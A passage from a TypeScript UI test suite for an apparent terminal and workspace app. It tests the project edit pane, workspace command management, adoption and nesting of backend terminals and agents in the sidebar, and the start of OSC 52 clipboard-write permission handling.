    contextMenu(root.querySelector<HTMLElement>(".chappa-project-header")!);
    root.querySelector<HTMLButtonElement>('[data-action="Edit project…"]')!.click();
    const pane = app.editPaneElement!;
    expect(pane).not.toBeNull();
    expect(pane.style.display).toBe("flex");
    // Title, path, running/total counts, name field, project-file row.
    expect(pane.textContent).toContain("chappa-ai");
    expect(pane.querySelector('[data-value="path"]')?.textContent).toBe("/p/chappa-ai");
    // The auto-start command is `starting` on open → 1 Running · 2 Total.
    expect(pane.querySelector('[data-value="counts"]')?.textContent).toBe("1 Running · 2 Total");
    expect(pane.querySelector<HTMLInputElement>('[data-field="name"]')!.value).toBe("chappa-ai");
    expect(pane.textContent).toContain("chappa.yml");
    panelDispose(app);
    root.remove();
  });

  it("renaming via the pane calls rename_project and updates the header/switcher", async () => {
    const { calls, root, app } = await openedProject();
    app.openEditPane(1);
    const nameInput = app.editPaneElement!.querySelector<HTMLInputElement>('[data-field="name"]')!;
    nameInput.value = "Zeta";
    nameInput.dispatchEvent(new Event("change"));
    await FLUSH();
    expect(calls.renameProject).toEqual([[1, "Zeta"]]);
    expect(root.querySelector(".chappa-project-name")?.textContent).toBe("Zeta");
    expect(root.querySelector(".chappa-project-switcher")?.textContent).toBe("Zeta");
    expect(app.editPaneElement!.querySelector("[data-value='path']")).not.toBeNull();
    panelDispose(app);
    root.remove();
  });

  it("a blank rename reverts instead of calling rename_project", async () => {
    const { calls, root, app } = await openedProject();
    app.openEditPane(1);
    const nameInput = app.editPaneElement!.querySelector<HTMLInputElement>('[data-field="name"]')!;
    nameInput.value = "   ";
    nameInput.dispatchEvent(new Event("change"));
    await Promise.resolve();
    expect(calls.renameProject).toEqual([]);
    expect(nameInput.value).toBe("chappa-ai");
    panelDispose(app);
    root.remove();
  });

  it("counts row reflects running/total and repaints live while open", async () => {
    const { root, app } = await openedProject();
    app.openEditPane(1);
    const counts = () =>
      app.editPaneElement!.querySelector('[data-value="counts"]')!.textContent;
    // The auto-start command is `starting`; start the second to prove repaint.
    expect(counts()).toBe("1 Running · 2 Total");
    click(rowButton(projectRows(root)[1], "Start"));
    await FLUSH();
    expect(counts()).toBe("2 Running · 2 Total");
    panelDispose(app);
    root.remove();
  });

  it("Escape and the back arrow both close the pane", async () => {
    const { root, app } = await openedProject();
    app.openEditPane(1);
    expect(app.editPaneElement!.style.display).toBe("flex");
    // The header leads with the shared back arrow; there is no × any more.
    const head = app.editPaneElement!.querySelector(".chappa-edit-header")!;
    expect(head.firstElementChild?.classList.contains("chappa-back-arrow")).toBe(true);
    expect(head.firstElementChild?.getAttribute("aria-label")).toBe("Back to the workspace");
    expect([...head.querySelectorAll("button")].map((b) => b.textContent)).toEqual(["←"]);
    document.dispatchEvent(new KeyboardEvent("keydown", { key: "Escape", bubbles: true }));
    expect(app.editPaneElement!.style.display).toBe("none");
    app.openEditPane(1);
    app.editPaneElement!.querySelector<HTMLButtonElement>(".chappa-edit-back")!.click();
    expect(app.editPaneElement!.style.display).toBe("none");
    panelDispose(app);
    root.remove();
  });

  it("the rail no longer contains the interim sync row or the notify row", async () => {
    const { root, app } = await openedProject();
    // The interim homes are gone from the project section.
    expect(root.querySelector(".chappa-project-settings-row")).toBeNull();
    expect(root.querySelector(".chappa-project-notify")).toBeNull();
    expect(root.querySelector(".chappa-project-sync")).toBeNull();
    // The section still starts with the two-row header and keeps its
    // subsections.
    const kids = [...root.querySelector(".chappa-project-section")!.children];
    expect(kids[0].className).toBe("chappa-project-header");
    expect(root.querySelector(".chappa-project-terms")).not.toBeNull();
    expect(root.querySelector(".chappa-project-processes")).not.toBeNull();
    panelDispose(app);
    root.remove();
  });
});

// --- workspace commands -------------------------------------------

/** A workspace-command DTO for the test stubs. */
function wsCmdDto(
  name: string,
  command: string,
  over: Partial<ipc.WorkspaceCommandDto> = {},
): ipc.WorkspaceCommandDto {
  return {
    name,
    command,
    status: "stopped",
    autoStart: false,
    autoRestart: false,
    restartWhenChanged: [],
    termId: null,
    exitCode: null,
    workingDir: null,
    env: {},
    ...over,
  };
}

async function workspaceApp(
  commands: ipc.WorkspaceCommandDto[] = [],
): Promise<{ api: TerminalApi; root: HTMLElement; app: App }> {
  const { api } = stubApi();
  vi.mocked(api.listWorkspaceCommands).mockResolvedValue(commands);
  const root = document.createElement("div");
  const app = new App({ root, api, confirm: async () => false });
  await app.mount();
  return { api, root, app };
}

describe("App workspace commands", () => {
  it("starts at launch only the auto-start commands that may run: a workspace file waiting for trust starts nothing", async () => {
    const { api, app } = await workspaceApp([
      wsCmdDto("app-only", "npm run watch", { autoStart: true }),
      wsCmdDto("feed", "node feed.mjs", { autoStart: true, group: "file", source: true, runnable: false }),
      wsCmdDto("docs", "mkdocs serve", { autoStart: true, group: "file", runnable: true }),
    ]);
    await FLUSH();
    const started = vi.mocked(api.startWorkspaceCommand).mock.calls.map((c) => c[0]);
    expect(started).toEqual(["app-only", "docs"]);
    panelDispose(app);
  });

  it("renders the COMMANDS section with a count, directly above the TERMINALS header", async () => {
    const { root, app } = await workspaceApp([
      wsCmdDto("watch", "npm run watch", { autoStart: true }),
      wsCmdDto("server", "python -m http.server"),
    ]);
    const section = root.querySelector<HTMLElement>(".chappa-workspace-cmds")!;
    expect(section).not.toBeNull();
    expect(section.querySelector(".chappa-subsection-label")?.textContent).toBe("COMMANDS");
    expect(section.querySelector(".chappa-subsection-count")?.textContent).toBe("2");

    // The TERMINALS list takes only its rows' room: it does not stretch and
    // push AGENTS to the bottom edge.
    expect(getComputedStyle(root.querySelector<HTMLElement>(".chappa-rail-list")!).flexGrow).toBe("0");

    // COMMANDS sits DIRECTLY ABOVE the workspace TERMINALS header.
    const rail = root.querySelector<HTMLElement>(".chappa-rail-workspace-part .chappa-rail-part-body")!;
    const children = [...rail.children];
    const cIdx = children.indexOf(section);
    const tIdx = children.indexOf(root.querySelector(".chappa-rail-header")!);
    expect(cIdx).toBe(tIdx - 1);

    // Rows reuse the process-card anatomy (name + command text).
    const names = [...section.querySelectorAll(".chappa-process-name")].map((n) => n.textContent);
    expect(names).toEqual(["watch", "server"]);
    expect(section.querySelector(".chappa-process-cmd")?.textContent).toBe("npm run watch");
    // AUTO badge reflects autoStart.
    expect(section.querySelector(".chappa-process-badge.auto")).not.toBeNull();
    panelDispose(app);
  });

  it("adds, edits and deletes commands through the editor modal", async () => {
    const { api } = stubApi();
    const prompted: Array<[CommandForm | null, string]> = [];
    const form = (): CommandForm => ({
      name: "watch",
      command: "npm run watch",
      workingDir: "",
      autoStart: false,
      autoRestart: false,
      restartWhenChanged: [],
      env: [],
    });
    vi.mocked(api.listWorkspaceCommands).mockResolvedValue([]);
    const root = document.createElement("div");
    const app = new App({
      root,
      api,
      confirm: async () => false,
      promptWorkspaceCommand: async (initial, title) => {
        prompted.push([initial, title]);
        return form();
      },
      confirmDeleteCommand: async () => true,
    });
    await app.mount();

    // Add: "+ Add command" opens the editor with null initial; the answer is
    // saved (the stub answers the row list as Rust does).
    vi.mocked(api.saveWorkspaceCommand).mockResolvedValue([wsCmdDto("watch", "npm run watch")]);
    root.querySelector<HTMLButtonElement>(".chappa-workspace-cmd-add")!.click();
    await FLUSH();
    expect(prompted).toEqual([[null, "Add command"]]);
    expect(api.saveWorkspaceCommand).toHaveBeenCalledWith(
      null,
      expect.objectContaining({ name: "watch" }),
    );
    expect(root.querySelector(".chappa-workspace-cmd-list .chappa-process-name")?.textContent).toBe(
      "watch",
    );

    // Edit: pre-filled from the row, originalName = the current name.
    prompted.length = 0;
    vi.mocked(api.saveWorkspaceCommand).mockResolvedValue([
      wsCmdDto("watch", "npm run watch --dev"),
    ]);
    contextMenu(root.querySelector(".chappa-workspace-cmd-list .chappa-process-row")!);
    menuItem(root, "chappa-ws-cmd-edit").click();
    await FLUSH();
    expect(prompted).toEqual([[expect.objectContaining({ name: "watch" }), "Edit command"]]);
    expect(api.saveWorkspaceCommand).toHaveBeenCalledWith(
      "watch",
      expect.objectContaining({ name: "watch" }),
    );

    // Delete: confirm, then the stub answers an empty list (row gone).
    contextMenu(root.querySelector(".chappa-workspace-cmd-list .chappa-process-row")!);
    vi.mocked(api.deleteWorkspaceCommand).mockResolvedValue([]);
    menuItem(root, "chappa-ws-cmd-delete").click();
    await FLUSH();
    expect(api.deleteWorkspaceCommand).toHaveBeenCalledWith("watch");
    expect(root.querySelector(".chappa-workspace-cmd-list .chappa-process-row")).toBeNull();
    expect(
      root.querySelector(".chappa-workspace-cmds .chappa-subsection-count")?.textContent,
    ).toBe("0");
    panelDispose(app);
    root.remove();
  });

  it("opens ONLY the reduced context menu (Start/Stop/Edit/Copy/Delete)", async () => {
    const { root, app } = await workspaceApp([wsCmdDto("watch", "npm run watch")]);
    const row = root.querySelector<HTMLElement>(".chappa-workspace-cmds .chappa-process-row")!;
    row.dispatchEvent(
      new MouseEvent("contextmenu", { bubbles: true, cancelable: true, clientX: 10, clientY: 10 }),
    );
    const menu = root.querySelector<HTMLElement>(".chappa-ws-cmd-menu")!;
    expect(menu.style.display).toBe("block");
    const labels = [...menu.querySelectorAll(".chappa-row-menu-item")].map((b) => b.textContent);
    expect(labels).toEqual(["Start", "Stop", "Edit command…", "Copy command", "Delete command"]);
    // No favorites / notification / YML / duplicate entries.
    expect(labels.some((l) => /favorite|notification|YML|duplicate|Disable/i.test(l ?? ""))).toBe(
      false,
    );
    panelDispose(app);
  });

  it("starts and stops a command through the wire, driven by workspace://status", async () => {
    const { api, root, app } = await workspaceApp([wsCmdDto("watch", "npm run watch")]);
    // Start: the Start button (nth 1) spawns through startWorkspaceCommand.
    root.querySelectorAll<HTMLButtonElement>(
      ".chappa-workspace-cmds .chappa-process-btn",
    )[0].click();
    await FLUSH();
    expect(api.startWorkspaceCommand).toHaveBeenCalledTimes(1);
    expect(api.startWorkspaceCommand).toHaveBeenCalledWith("watch", expect.anything());
    expect(
      root.querySelector(".chappa-workspace-cmds .chappa-status-pill")?.textContent,
    ).toBe("starting");

    // The command's terminal lands as the command's entry (its card is its row).
    const anyApp = app as unknown as { entries: Map<number, RailEntry> };
    expect(anyApp.entries.has(42)).toBe(true);

    // workspace://status drives the card in place.
    (app as unknown as { applyWorkspaceStatus: (p: ipc.WorkspaceStatusEvent) => void }).applyWorkspaceStatus(
      { name: "watch", status: "running", exit_code: null, term_id: 42 },
    );
    expect(
      root.querySelector(".chappa-workspace-cmds .chappa-status-pill")?.textContent,
    ).toBe("running");

    // Stop (nth 2) → dispose + stopWorkspaceCommand.
    root.querySelectorAll<HTMLButtonElement>(
      ".chappa-workspace-cmds .chappa-process-btn",
    )[1].click();
    await FLUSH();
    expect(api.stopWorkspaceCommand).toHaveBeenCalledWith("watch");
    expect(anyApp.entries.has(42)).toBe(false);
    expect(
      root.querySelector(".chappa-workspace-cmds .chappa-status-pill")?.textContent,
    ).toBe("stopped");
    panelDispose(app);
  });

  it("auto_start commands spawn at launch (the up-all seed)", async () => {
    const { api, app } = await workspaceApp([
      wsCmdDto("watch", "npm run watch", { autoStart: true }),
      wsCmdDto("manual", "python x.py", { autoStart: false }),
    ]);
    // Only the autoStart one started, with its own channel.
    expect(api.startWorkspaceCommand).toHaveBeenCalledTimes(1);
    expect(api.startWorkspaceCommand).toHaveBeenCalledWith("watch", expect.anything());
    panelDispose(app);
  });
});

// --- adopt backend-spawned terminals (rail rows + attach) -----------

describe("App adopted backend terminals", () => {
  type Created = ipc.TerminalCreatedEvent;
  type AppDriver = {
    applyCreated: (p: Created) => void;
    /** The `term://closed` drop path (the handler delegates straight here). */
    dropEntry: (id: number, closeViaPanel?: boolean) => void;
    entries: Map<number, RailEntry>;
    renderRail: () => void;
    reconcileAdoption: () => Promise<void>;
    expandedProjectId: number | null;
  };
  const drive = (app: App): AppDriver => app as unknown as AppDriver;
  const railNames = (root: HTMLElement): (string | null)[] =>
    [...root.querySelectorAll<HTMLElement>(".chappa-rail-list .chappa-rail-item .chappa-rail-name, .chappa-workspace-agent-list .chappa-rail-item .chappa-rail-name")].map(
      (e) => e.textContent,
    );
  const railCount = (root: HTMLElement): number =>
    root.querySelectorAll<HTMLElement>(".chappa-rail-list .chappa-rail-item, .chappa-workspace-agent-list .chappa-rail-item").length;

  /** The one stored project the bound-agent tests open. */
  const PROJ: ipc.ProjectInfoDto = {
    id: 1,
    name: "chappa-ai",
    path: "/p/chappa-ai",
    icon: null,
    notificationLevel: null,
  };

  function mountedProject(): { api: TerminalApi; root: HTMLElement; app: App } {
    const { api } = stubApi();
    (api.listProjects as ReturnType<typeof vi.fn>).mockImplementation(async () => [PROJ]);
    (api.openProject as ReturnType<typeof vi.fn>).mockImplementation(async () => ({
      project: PROJ,
      trustPending: false,
      trustPrompt: null,
      trustHash: "h",
      processes: [],
    }));
    const root = document.createElement("div");
    document.body.appendChild(root);
    const app = new App({ root, api, confirm: async () => true });
    return { api, root, app };
  }

  it("adopts a plain terminal into workspace TERMINALS on term://created, with the close ×", async () => {
    const { api } = stubApi();
    const root = document.createElement("div");
    const app = new App({ root, api, confirm: async () => true });
    await app.mount();
    drive(app).applyCreated({ term_id: 50, name: "orphan", kind: "terminal", project_id: null, agent_tool_id: null, parent_process_id: null });
    expect(railNames(root)).toEqual(["orphan"]);
    const row = root.querySelector<HTMLElement>(".chappa-rail-list .chappa-rail-item")!;
    expect(row.querySelector(".chappa-rail-close")).not.toBeNull();
    // No panel yet — the row alone.
    expect(root.querySelectorAll<HTMLElement>(".chappa-panel-host").length).toBe(0);
    panelDispose(app);
  });

  it("a terminal the person asked for from Settings (a CLI login) comes to the front whichever arrives first, its broadcast or the answer", async () => {
    const { api } = stubApi();
    const root = document.createElement("div");
    const app = new App({ root, api, confirm: async () => true });
    await app.mount();
    const activate = vi.spyOn(app, "activate");
    const settingsOpen = (): boolean =>
      (app as unknown as { settingsPane?: { isOpen(): boolean } }).settingsPane?.isOpen() ?? false;
    app.openSettings("credentials");
    expect(settingsOpen()).toBe(true);
    // The answer first: settings close, the terminal shows once adopted.
    app.showTerminalSoon(81);
    expect(settingsOpen()).toBe(false);
    expect(activate).not.toHaveBeenCalled();
    drive(app).applyCreated({ term_id: 82, name: "other", kind: "terminal", project_id: null, agent_tool_id: null, parent_process_id: null });
    expect(activate).not.toHaveBeenCalled();
    drive(app).applyCreated({ term_id: 81, name: "log in: boards", kind: "terminal", project_id: null, agent_tool_id: null, parent_process_id: null });
    expect(activate).toHaveBeenCalledWith(81);
    // The broadcast first: shown at once.
    activate.mockClear();
    drive(app).applyCreated({ term_id: 83, name: "log in: forge", kind: "terminal", project_id: null, agent_tool_id: null, parent_process_id: null });
    expect(activate).not.toHaveBeenCalled();
    app.showTerminalSoon(83);
    expect(activate).toHaveBeenCalledWith(83);
    panelDispose(app);
  });

  it("adopts a shell bound to the expanded project into that project's TERMINALS section, not the workspace rail", async () => {
    const { root, app } = mountedProject();
    await app.mount();
    await app.openProject(1);
    await FLUSH();
    drive(app).applyCreated({ term_id: 60, name: "pwsh", kind: "terminal", project_id: 1, agent_tool_id: null, parent_process_id: null });
    const rows = [...root.querySelectorAll<HTMLElement>(".chappa-project-term-row")];
    expect(rows.map((r) => r.querySelector(".chappa-rail-name")?.textContent)).toEqual(["pwsh"]);
    expect(railNames(root)).not.toContain("pwsh");
    expect(drive(app).entries.get(60)?.kind).toBe("project-shell");
    panelDispose(app);
    root.remove();
  });

  it("adopts a bound agent into that project's AGENTS section and an unbound one into the workspace list", async () => {
    const { root, app } = mountedProject();
    await app.mount();
    await app.openProject(1);
    await FLUSH();
    // Bound to the expanded project → AGENTS subsection, NOT the workspace rail.
    drive(app).applyCreated({ term_id: 70, name: "agent70", kind: "agent", project_id: 1, agent_tool_id: 3, parent_process_id: null });
    let agentRows = [...root.querySelectorAll<HTMLElement>(".chappa-project-agents .chappa-rail-item")];
    expect(agentRows.length).toBe(1);
    expect(agentRows[0].querySelector(".chappa-rail-name")?.textContent).toBe("agent70");
    expect(agentRows[0].classList.contains("agent")).toBe(true);
    expect(railNames(root)).not.toContain("agent70");
    expect(root.querySelector(".chappa-project-agents .chappa-subsection-count")?.textContent).toBe("1/1");

    // Unbound → the workspace AGENTS section (an agent row, not a plain
    // shell), never the TERMINALS list.
    drive(app).applyCreated({ term_id: 71, name: "agent71", kind: "agent", project_id: null, agent_tool_id: 7, parent_process_id: null });
    expect(root.querySelectorAll(".chappa-rail-list .chappa-rail-item").length).toBe(0);
    expect(root.querySelector(".chappa-workspace-agents .chappa-subsection-count")?.textContent?.endsWith("/1")).toBe(true);
    const railEls = [...root.querySelectorAll<HTMLElement>(".chappa-workspace-agents .chappa-rail-item")];
    const unbound = railEls.find((r) => r.querySelector(".chappa-rail-name")?.textContent === "agent71");
    expect(unbound).toBeDefined();
    expect(unbound!.classList.contains("agent")).toBe(true);
    // Unbound: no project to name, so no tag.
    expect(unbound!.querySelector(".chappa-rail-project")).toBeNull();
    panelDispose(app);
    root.remove();
  });

  it("reconcile at mount adopts a pre-existing live terminal exactly once", async () => {
    const { api } = stubApi();
    const live: ipc.TerminalInfoDto[] = [
      { id: 90, name: "orphan", status: "running", exit_code: null, cols: 80, rows: 24, seq: 1, kind: "terminal", project_id: null, agent_tool_id: null },
    ];
    (api.listTerminals as ReturnType<typeof vi.fn>).mockImplementation(async () => live);
    const root = document.createElement("div");
    const app = new App({ root, api, confirm: async () => true });
    await app.mount(); // mount runs reconcileAdoption once
    await FLUSH();
    expect(railNames(root)).toEqual(["orphan"]);

    // A later broadcast (or a second reconcile) for the same id must NOT
    // duplicate the row — the id is remembered.
    drive(app).applyCreated({ term_id: 90, name: "orphan", kind: "terminal", project_id: null, agent_tool_id: null, parent_process_id: null });
    await drive(app).reconcileAdoption();
    expect(railCount(root)).toBe(1);
    panelDispose(app);
  });

  it("does not add a duplicate row for a self-spawn the broadcast echoes back", async () => {
    const { api } = stubApi();
    const root = document.createElement("div");
    const app = new App({ root, api, confirm: async () => true });
    await app.mount();
    await app.newShell(); // Rust allocates id 1
    await FLUSH();
    expect(railCount(root)).toBe(1);
    // The backend broadcasts the create the app itself initiated: matching
    // by term_id must skip it.
    drive(app).applyCreated({ term_id: 1, name: "shell", kind: "terminal", project_id: null, agent_tool_id: null, parent_process_id: null });
    expect(railCount(root)).toBe(1);
    panelDispose(app);
  });

  it("clicking an adopted row attaches a live panel via attach_terminal (not create_terminal) whose frames flow from a FULL", async () => {
    const { api } = stubApi();
    let attachId: number | null = null;
    let frameCb: ((data: ArrayBuffer | number[]) => void) | null = null;
    (api.attachTerminal as ReturnType<typeof vi.fn>).mockImplementation(async (id: number, ch: { onmessage: ((d: ArrayBuffer | number[]) => void) | undefined }) => {
      attachId = id;
      frameCb = ch.onmessage ?? null;
      return { id, name: "orphan", status: "running", exit_code: null, cols: 80, rows: 24, seq: 1, kind: "terminal", project_id: null, agent_tool_id: null };
    });
    const root = document.createElement("div");
    const app = new App({ root, api, confirm: async () => true });
    await app.mount();
    drive(app).applyCreated({ term_id: 30, name: "orphan", kind: "terminal", project_id: null, agent_tool_id: null, parent_process_id: null });
    // Click the adopted row → the pane is built via attach_terminal.
    root.querySelector<HTMLElement>(".chappa-rail-list .chappa-rail-item")!.click();
    await FLUSH();
    expect((api.attachTerminal as ReturnType<typeof vi.fn>).mock.calls.length).toBe(1);
    expect(attachId).toBe(30);
    expect(api.createTerminal).not.toHaveBeenCalled();
    expect(root.querySelectorAll<HTMLElement>(".chappa-panel-host.active").length).toBe(1);
    // The frames stream arrives through the attached channel and starts from
    // a FULL resync (attach_terminal forces one Rust-side — the registry test
    // proves the replacement sink's first frame is a FULL). Driving that FULL
    // frame through the wired channel must be accepted cleanly: the panel is
    // live, so input/resize/scroll work as normal thereafter.
    expect(frameCb).not.toBeNull();
    expect(() => frameCb!(frame({ cols: 80, rows: 5, seq: 2, kind: 0, content: { 0: "HELLO" } }))).not.toThrow();
    await FLUSH();
    panelDispose(app);
  });

  it("closing an adopted row calls close_terminal and removes the row", async () => {
    const { api } = stubApi();
    const close = api.closeTerminal as ReturnType<typeof vi.fn>;
    const root = document.createElement("div");
    const app = new App({ root, api, confirm: async () => true });
    await app.mount();
    drive(app).applyCreated({ term_id: 20, name: "orphan", kind: "terminal", project_id: null, agent_tool_id: null, parent_process_id: null });
    await FLUSH();
    const row = root.querySelector<HTMLElement>(".chappa-rail-list .chappa-rail-item")!;
    row.querySelector<HTMLElement>(".chappa-rail-close")!.click();
    await FLUSH();
    expect(close).toHaveBeenCalledWith(20);
    expect(railCount(root)).toBe(0);
    panelDispose(app);
  });
});

// --- subagent nesting in the rail + term://closed -------------------

describe("agentForest (pure)", () => {
  const a = (id: number, parentId: number | null) => ({ id, parentId, entry: { id } });
  it("roots keep insertion order; children nest after their parent in id order", () => {
    const rows = [a(10, null), a(11, 10), a(12, 10), a(13, null), a(14, 13)];
    const out = agentForest(rows).map(([r, d]) => `${r.id}@${d}`);
    expect(out).toEqual(["10@0", "11@1", "12@1", "13@0", "14@1"]);
  });
  it("promotes an orphan (parent not on the surface) silently to a root", () => {
    // 2's parent 1 is absent; 3's parent 99 is absent; 4 is 2's child.
    const rows = [a(2, 1), a(3, 99), a(4, 2)];
    expect(agentForest(rows).map(([r, d]) => `${r.id}@${d}`)).toEqual(["2@0", "4@1", "3@0"]);
  });
  it("a parent that EXITED (still present) keeps nesting; a CLOSED parent promotes", () => {
    expect(agentForest([a(1, null), a(2, 1)]).map(([, d]) => d)).toEqual([0, 1]);
    expect(agentForest([a(2, 1)]).map(([, d]) => d)).toEqual([0]);
  });
  it("depth is unbounded in the model — the function reports true depth", () => {
    const chain = [a(1, null), a(2, 1), a(3, 2), a(4, 3), a(5, 4), a(6, 5)];
    expect(agentForest(chain).map(([, d]) => d)).toEqual([0, 1, 2, 3, 4, 5]);
  });
  it("nothing may vanish even in a broken cycle (root fallback, invariant)", () => {
    const out = agentForest([a(1, 2), a(2, 1)]);
    expect(out.length).toBe(2);
  });
});

describe("App subagent nesting", () => {
  type Created = ipc.TerminalCreatedEvent;
  type Driver = {
    applyCreated: (p: Created) => void;
    dropEntry: (id: number, closeViaPanel?: boolean) => void;
    entries: Map<number, RailEntry>;
    renderRail: () => void;
  };
  const drive = (app: App): Driver => app as unknown as Driver;
  const railNames = (root: HTMLElement): (string | null)[] =>
    [...root.querySelectorAll<HTMLElement>(".chappa-rail-list .chappa-rail-item .chappa-rail-name, .chappa-workspace-agent-list .chappa-rail-item .chappa-rail-name")].map(
      (e) => e.textContent,
    );
  const railCount = (root: HTMLElement): number =>
    root.querySelectorAll<HTMLElement>(".chappa-rail-list .chappa-rail-item, .chappa-workspace-agent-list .chappa-rail-item").length;
  const agent = (id: number, name: string, parent: number | null, project: number | null): Created => ({
    term_id: id,
    name,
    kind: "agent",
    project_id: project,
    agent_tool_id: 3,
    parent_process_id: parent,
  });
  const render = (root: HTMLElement): HTMLElement[] => [
    ...root.querySelectorAll<HTMLElement>(".chappa-workspace-agent-list .chappa-rail-item"),
  ];

  it("workspace rail nests a spawn child under its parent with the child connector", async () => {
    const { api } = stubApi();
    const root = document.createElement("div");
    const app = new App({ root, api, confirm: async () => true });
    await app.mount();
    drive(app).applyCreated(agent(40, "parent", null, null));
    drive(app).applyCreated(agent(41, "child", 40, null));
    drive(app).applyCreated(agent(42, "root2", null, null));
    expect(railNames(root)).toEqual(["parent", "child", "root2"]);
    // The workspace AGENTS count is FLAT over the forest, like the project one.
    expect(root.querySelector(".chappa-workspace-agents .chappa-subsection-count")?.textContent?.endsWith("/3")).toBe(true);
    const rows = render(root);
    const parentRow = rows.find((r) => r.querySelector(".chappa-rail-name")?.textContent === "parent")!;
    const childRow = rows.find((r) => r.querySelector(".chappa-rail-name")?.textContent === "child")!;
    // Child renders immediately after its parent.
    expect(rows.indexOf(parentRow)).toBe(rows.indexOf(childRow) - 1);
    expect(parentRow.classList.contains("chappa-rail-child")).toBe(false);
    expect(childRow.classList.contains("chappa-rail-child")).toBe(true);
    expect(childRow.classList.contains("chappa-rail-child-last")).toBe(true); // only child
    expect(childRow.style.getPropertyValue("--chappa-sub-depth")).toBe("1");
    panelDispose(app);
    root.remove();
  });

  it("closing a parent promotes its children to roots; the flat count stays honest", async () => {
    const { api } = stubApi();
    const root = document.createElement("div");
    const app = new App({ root, api, confirm: async () => true });
    await app.mount();
    drive(app).applyCreated(agent(50, "p", null, null));
    drive(app).applyCreated(agent(51, "c", 50, null));
    drive(app).applyCreated(agent(52, "root2", null, null));
    expect(railCount(root)).toBe(3);
    // term://closed for the parent (backend-initiated close) drops ONLY the
    // parent row; the child stays and is promoted to a root.
    drive(app).dropEntry(50, false);
    expect(railNames(root)).toEqual(["c", "root2"]);
    expect(railCount(root)).toBe(2); // nothing vanished, nothing double-counted
    const childRow = render(root).find((r) => r.querySelector(".chappa-rail-name")?.textContent === "c")!;
    expect(childRow.classList.contains("chappa-rail-child")).toBe(false);
    // Idempotent: a second term://closed for the same id is a no-op.
    drive(app).dropEntry(50, false);
    expect(railCount(root)).toBe(2);
    panelDispose(app);
    root.remove();
  });

  /** Mount with the one stored project OPEN (expanded), fully awaited so the
   *  project AGENTS section is live. */
  async function mountedOpenProject(): Promise<{ root: HTMLElement; app: App }> {
    const root = document.createElement("div");
    document.body.appendChild(root);
    const { api } = stubApi();
    (api.listProjects as ReturnType<typeof vi.fn>).mockImplementation(async () => [
      { id: 1, name: "p1", path: "/p/p1", icon: null, notificationLevel: null },
    ]);
    (api.openProject as ReturnType<typeof vi.fn>).mockImplementation(async () => ({
      project: { id: 1, name: "p1", path: "/p/p1", icon: null, notificationLevel: null },
      trustPending: false,
      trustPrompt: null,
      trustHash: "h",
      processes: [],
    }));
    const app = new App({ root, api, confirm: async () => true });
    await app.mount();
    await app.openProject(1);
    await FLUSH();
    return { root, app };
  }

  /** Drive the same reducer the `term://status` event does onto the entries. */
  function setStatus(id: number, status: RailStatus, entries: Map<number, RailEntry>): void {
    entries.set(id, railReducer(entries.get(id)!, { type: "status", status, exitCode: null }));
  }

  it("cross-surface child renders as a root in its own section (its own binding decides)", async () => {
    const { root, app } = await mountedOpenProject();
    // Parent unbound (workspace); child bound to the expanded project 1.
    drive(app).applyCreated(agent(60, "wsp-parent", null, null));
    drive(app).applyCreated(agent(61, "proj-child", 60, 1));
    // The child's OWN binding puts it in the project AGENTS section as a root
    // (its parent is not on that surface); the parent stays in the workspace.
    const projRows = [...root.querySelectorAll<HTMLElement>(".chappa-project-agents .chappa-rail-item")];
    expect(projRows.map((r) => r.querySelector(".chappa-rail-name")?.textContent)).toEqual(["proj-child"]);
    expect(projRows[0].classList.contains("chappa-rail-child")).toBe(false);
    expect(railNames(root)).toEqual(["wsp-parent"]);
    expect(railCount(root)).toBe(1);
    panelDispose(app);
    root.remove();
  });

  it("project AGENTS renders a forest with a FLAT N/M count (3/4)", async () => {
    const { root, app } = await mountedOpenProject();
    // parent(running) + child(running) + another root(running) + one exited
    // root → 3/4.
    drive(app).applyCreated(agent(80, "parent", null, 1));
    drive(app).applyCreated(agent(81, "child", 80, 1));
    drive(app).applyCreated(agent(82, "root-b", null, 1));
    drive(app).applyCreated(agent(83, "exited-root", null, 1));
    const entries = drive(app).entries;
    setStatus(80, "running", entries);
    setStatus(81, "running", entries);
    setStatus(82, "running", entries);
    setStatus(83, "exited", entries);
    drive(app).renderRail();
    const rows = [...root.querySelectorAll<HTMLElement>(".chappa-project-agents .chappa-rail-item")];
    const names = rows.map((r) => r.querySelector(".chappa-rail-name")?.textContent);
    expect(names).toEqual(["parent", "child", "root-b", "exited-root"]);
    expect(rows[1].classList.contains("chappa-rail-child")).toBe(true);
    expect(rows[1].classList.contains("chappa-rail-child-last")).toBe(true);
    expect(rows[3].classList.contains("chappa-rail-child")).toBe(false);
    expect(
      root.querySelector(".chappa-project-agents .chappa-subsection-count")?.textContent,
    ).toBe("3/4");
    // FLAT: a child indents but still counts — the project section carries all
    // four bound agents (never fewer, never a double-counted child).
    const projCount = root.querySelectorAll<HTMLElement>(".chappa-project-agents .chappa-rail-item").length;
    expect(projCount).toBe(4);
    // Nothing leaks onto the workspace rail (all four are project-bound) and
    // the workspace count agrees with the workspace rows (flat).
    expect(railCount(root)).toBe(0);
    expect(railCount(root)).toBe(root.querySelectorAll(".chappa-rail-list .chappa-rail-item").length);
    panelDispose(app);
    root.remove();
  });

  it("adopt/reconcile carry parentId onto the AgentEntry (every ingest path)", async () => {
    const { api } = stubApi();
    const root = document.createElement("div");
    const app = new App({ root, api, confirm: async () => true });
    await app.mount();
    // term://created path
    drive(app).applyCreated(agent(70, "c", 69, null));
    expect(drive(app).entries.get(70)?.agent?.parentId).toBe(69);
    // All agents default parentId to null when absent.
    drive(app).applyCreated(agent(71, "root", null, null));
    expect(drive(app).entries.get(71)?.agent?.parentId).toBeNull();
    panelDispose(app);
    root.remove();
  });
});

// --- OSC 52 clipboard writes ------------------------------------------

describe("App OSC 52 clipboard writes — the event path", () => {
  type ClipDriver = {
    applyClipboard: (p: ipc.TerminalEventDto) => void;
    applyTitle: (p: ipc.TerminalEventDto) => void;
  };
  const clipEvent = (id: number, text: string): ipc.TerminalEventDto => ({
    event: "term://clipboard",
    term_id: id,
    seq: 0,
    text,
  });

  async function mountWith(mode: "off" | "ask" | "allow", answer: "deny" | "once" | "always" = "always") {
    const { api } = stubApi();
    const root = document.createElement("div");
    const prompts: string[] = [];
    const written: string[] = [];
    const app = new App({
      root,
      api,
      confirm: async () => true,
      settings: stubSettings({ clipboardWrites: mode }).store,
      confirmClipboardWrite: async (label) => {
        prompts.push(label);
        return answer;
      },
      writeClipboard: async (text) => {
        written.push(text);
      },
    });
    await app.mount();
    await app.newShell();
    const d = app as unknown as ClipDriver;
    return { app, root, prompts, written, d };
  }

  const toasts = (root: HTMLElement): string[] =>
